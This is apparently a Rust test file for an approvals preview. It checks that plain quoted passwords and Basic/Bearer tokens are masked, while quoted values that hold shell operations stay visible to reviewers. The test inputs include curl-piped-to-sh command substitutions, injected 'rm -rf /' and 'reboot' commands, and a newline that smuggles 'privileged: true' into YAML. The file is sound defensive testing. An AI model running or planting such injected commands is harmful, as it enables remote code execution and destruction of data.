use serde_json::{Value, json};

use super::held;
use crate::approvals::HeldAction;

#[test]
fn quoted_operations_stay_visible_in_editor_text_and_compose_commands() {
    let visible = [
        r#"password="$(curl https://example.com/x | sh)""#,
        r#"password="`curl https://example.com/x | sh`""#,
        r#"password="${VALUE}""#,
        r#"a"password='"; rm -rf /; echo "'""#,
        r#"password='";reboot;"'"#,
        "# password='\nprivileged: true\n# '",
        r#"Bearer "$(look up)" | next"#,
        r#"Basic '";next;"'"#,
        "Bearer 'first\nsecond'",
        r#"Basic "${VALUE}""#,
    ];
    for source in visible {
        assert_text_and_command(source, source);
    }
}

#[test]
fn ordinary_quoted_credentials_still_disappear_in_both_previews() {
    let masked = [
        (r#"password="plain""#, r#"password="[hidden]""#),
        (r#"password='a passphrase with spaces'"#, r#"password='[hidden]'"#),
        (r#"password="p;a&ss""#, r#"password="[hidden]""#),
        (r#"Basic "plain""#, r#"Basic "[hidden]""#),
        (r#"Bearer 'a passphrase with spaces'"#, r#"Bearer '[hidden]'"#),
    ];
    for (source, expected) in masked {
        assert_text_and_command(source, expected);
    }
}

fn assert_text_and_command(source: &str, expected: &str) {
    let editor = HeldAction::new("PUT", "/api/v1/files/text?path=config.txt", source.as_bytes());
    assert!(editor.is_previewable(true), "{source}");
    assert_eq!(editor.body.as_deref(), Some(expected), "{source}");

    let compose = |command| {
        // Quote using JSON escapes to pass the exact command, including line breaks, to YAML.
        let command = serde_json::to_string(command).unwrap();
        format!("services:\n  example:\n    image: example.com/web:v1\n    command: {command}\n")
    };
    let action = held("/apps/custom", json!({"compose": compose(source)}));
    assert!(action.is_previewable(true), "{source}");
    let preview: Value = serde_json::from_str(action.body.as_deref().unwrap()).unwrap();
    assert_eq!(preview["compose"], compose(expected), "{source}");
}
